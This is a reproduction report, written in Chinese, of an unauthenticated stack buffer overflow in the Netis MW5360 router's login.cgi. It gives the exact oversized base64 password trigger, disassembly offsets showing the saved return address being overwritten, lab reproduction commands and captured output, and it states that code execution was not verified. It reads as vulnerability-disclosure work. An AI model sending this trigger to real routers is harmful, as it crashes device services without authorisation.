# VULN-mw5360-08-stkof-login-password —— Netis MW5360 V1.0.1.7563 login.cgi password 栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`，CGI 分派表项 `login.cgi` → `login`（0x421858）
- 类型：CWE-121 栈缓冲区溢出 —— `Base64decode` 把 `password` 表单值的解码结果无长度检查
  地写进 login() 栈帧里 $fp+0x28 的 0x40 字节缓冲区
- 触发：未认证 `POST /cgi-bin/login.cgi`，表单 `password` = 400 个 base64 字符（解码为 300 字节）
- 可观察现象（对照 → 触发）：
  - 对照：`password=`base64("abcdef") → HTTP 200 body `["21"]`，`/var/log/boa.log` 无崩溃记录
  - 触发：`password=`base64(300 个 `'B'`) → HTTP 200 body `["21"]`（响应体在崩溃前已输出，
    与对照相同），但 `/var/log/boa.log` 新增 `./login.cgi(segv_handler+0x40)[0x4071d0]`
    （二进制自带 segv_handler 捕获到 SIGSEGV）
  - 之后 login.cgi 仍可访问（每次请求是独立 CGI 子进程）、`boa` 仍存活（`GET /login.html` → 200）
- 证据（本目录）：
  - `evidence/VULN-mw5360-08-stkof-login-password.pcap` —— 54 帧真实抓包（sha256 见 `evidence/SHA256SUMS`）
  - `poc/vuln-mw5360-08-stkof-login-password.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证即可触发、单次稳定崩掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计“稳定崩溃”的 A:H；同一溢出可控到保存的 `$ra`（被 0x42424242 覆盖），未进一步验证
代码执行，故不按 C/I 计分也不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`；`/cgi-bin/login.cgi` 本身就是登录入口，
  未认证可达。
- 不需要非默认配置：容器出厂 MIB 即可。
- 触发只需一个表单字段：`password`（base64 编码，解码后 ≥ 261 字节起越界到保存的 `$ra`）。
- 响应体不是判据：对照与触发都返回 HTTP 200 `["21"]`（该状态字在 login() 返回前已 printf 出去）。
  区分依据是 `/var/log/boa.log` 里的 segv_handler 行。
- login.cgi 不走全局 MIB 锁（`/tmp/lock_all.lock`），崩溃后不留锁，后续请求表现如常。
- 未验证：真实设备上是否同样；该溢出能否变成可控执行流/RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现：按 tag `:1.0.1.7563` 取仓库名；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name <name> <镜像名>`，`docker port <name> 80/tcp` 得宿主端口
- 容器内观测（lab 特有）：需要 `docker exec <name> /hostbin/busybox sh -c "cat /var/log/boa.log"`
  读取 boa 日志里的 segv 记录；真实设备上这一条就是串口/日志里的同一行。PoC 通过
  `docker ps` 按端口反查容器名，属于 lab 辅助步，不代表真实设备需要它。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv）
docker run -itdP --name mw5360_mem <镜像名>
PORT=$(docker port mw5360_mem 80/tcp | sed 's/.*://')
# 等健康检查 healthy / /login.html 200

# 2) 手动跑 PoC（可选先验证）
python3 poc/vuln-mw5360-08-stkof-login-password.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-08-stkof-login-password.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-08-stkof-login-password \
    --iface lo0 --capture-port $PORT --max-secs 30 --json

# 4) 写报告后，用同一 nonce 复跑（新容器）并回写 MANIFEST
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-08-stkof-login-password.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-08-stkof-login-password \
    --nonce <上一步 nonce> --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-08-stkof-login-password.pcap`，54 帧，11.9 KB
- sha256：`d61395b1ab8cf52146f1a6ca048d90739cf50dd2f66843daba4f986a8fcf431e`
- 本次运行 nonce：`RV-d558f920136cfdeade39827e`（`X-Repro-Nonce` 头，PCAP 原始字节里可检索到，
  repro-verify 已校验）
- 逐流摘要（`tshark -r ... -d tcp.port==56273,http -Y http`）：
  - frame 6: `POST /cgi-bin/login.cgi`（对照，Content-Length 17：`password=YWJjZGVm`）
    → frame 11: 200，body `5b223231225d` = `["21"]`
  - frame 20: `POST /cgi-bin/login.cgi`（触发，Content-Length 409：`password=QkJC…`，400 个
    base64 字符）→ frame 25: 200，body `["21"]`
  - frame 34: `POST /cgi-bin/login.cgi`（崩溃后，Content-Length 17：`password=YWJjZGVm`）
    → frame 39: 200，body `["21"]`
  - frame 47: `GET /login.html` → frame 49: 200（5107 字节）
  - 均从 127.0.0.1 临时端口发往 127.0.0.1:56273

### 5.2 关键响应 / 日志

PoC 在抓包 run（同 nonce）复跑时的输出：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] control: login.cgi password=base64('abcdef') -> HTTP 200 normal response: HTTP 200 body='["21"]'
[PASS] control: short password adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: oversized password request is accepted and answered by boa (HTTP 200): HTTP 200 body='["21"]'
[PASS] trigger: boa.log records login.cgi segv_handler (SIGSEGV): segv_count 0->1 tail=boa: starting server pid=26, port 80 | ./login.cgi(segv_handler+0x40)[0x4071d0]
[PASS] post-crash: login.cgi still answers a short password request: HTTP 200 body='["21"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/login.cgi password=<400 b64 chars> crashed netis.cgi in login() (Base64decode into 0x40 stack buffer at fp+0x28, $ra 260 bytes above): ...
```

静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）：

- CGI 分派表（0x43a5a0 起的数据段）里 `login.cgi` 的条目在 0x43a980：
  `{ "login.cgi" (0x425678), 0x421858, 2 }` → 处理函数 `login`（0x421858）。
- `login`（0x421858）栈帧 0x130：`sw $ra, 0x12c($sp)`、`sw $fp, 0x128($sp)`：
  - 0x421874–0x4218dc：四次 `memset(buf, 0, 0x40)`，缓冲区分别在 $fp+0x28、$fp+0x68、
    $fp+0xe8、$fp+0xa8（各 0x40 字节）
  - 0x4218f8：`get_form_value(params, "password")`（字符串 0x42932c）
  - 0x421928：`Base64decode(plt 0x42a370)`，$a0=`$fp+0x28`，$a1=`password` 值 —— 无长度检查
  - 0x42193c：`apmib_get(0x15e, $fp+0x68)` 取已存口令；0x421954：`strcmp($fp+0x28, $fp+0x68)`
  - 0x421a08：`lw $ra, 0x12c($sp)` / 0x421a14 `jr $ra`：保存的 `$ra` 在 `$fp+0x12c`
- `0x12c - 0x28 = 0x104 = 260` 字节：解码结果 ≥ 261 字节就覆盖保存的 `$ra`（中间依次越过
  $fp+0x68、$fp+0xa8、$fp+0xe8 三个缓冲区与 0x128 的保存 `$fp`）。400 个 base64 字符 → 300 字节
  → `$fp+0x128`/`$fp+0x12c` 都被 `0x42424242` 覆盖。
- 二进制自带 `segv_handler`（0x407190）捕获 SIGSEGV 后往 boa 日志打印
  `./login.cgi(segv_handler+0x40)[0x4071d0]`，与实测日志一致。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 对照 | `password=`base64("abcdef") | HTTP 200 `["21"]`、无崩溃 | HTTP 200 `["21"]`、segv_count 仍 0 |
| 触发 | `password=`base64(300 个 `'B'`) | 200（响应体为 `["21"]`，在崩溃前输出） | HTTP 200 `["21"]` |
| 触发证据 | 读 `/var/log/boa.log` | 出现 login.cgi 的 segv_handler 行 | `./login.cgi(segv_handler+0x40)[0x4071d0]` |
| 崩溃后 | 再发短 password 登录请求 | 仍 200 `["21"]`（单次 CGI 子进程崩溃） | HTTP 200 `["21"]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不崩 + 触发稳定 SIGSEGV（日志有 segv_handler 行）+ 服务存活」→ PASS
（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：溢出把保存的 `$ra` 覆盖为 `0x42424242`（`'B'*4`），足以稳定崩溃；但未构造
  可控跳转（需要知道栈/文本基址与可用 gadget，qemu-user 下栈地址随 ASLR 变）。“可控执行流”只
  到“可覆盖 `$ra` 的四字节”为止，未证实能执行任意代码，故 CVSS 只按 A:H 记 7.5。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上的栈布局、
  NX/ASLR 与是否有看门狗重启未测。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求；已登录态下 login.cgi 是否仍可调用
  未验证。
- **阈值未精确量化**：已测 6 字节（base64 8 字符）不崩、300 字节崩；精确临界值未逐字节标定
  （静态距离 `0x104 = 260`，含 NUL 需 ≥261 字节解码输出）。
- **未测 `login_app.cgi`（0x421a1c）**：另一个登录入口，未分析是否有同一模式。
- 未验证除 `password` 外的其它字段（login() 只读 `password` 一个表单值）。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-06-stkof-portfwcheck-ipaddr.md`、
  `REPORT-VULN-mw5360-07-stkof-quickset-ssid2g.md`（同为 Base64decode / strcpy 的栈溢出）
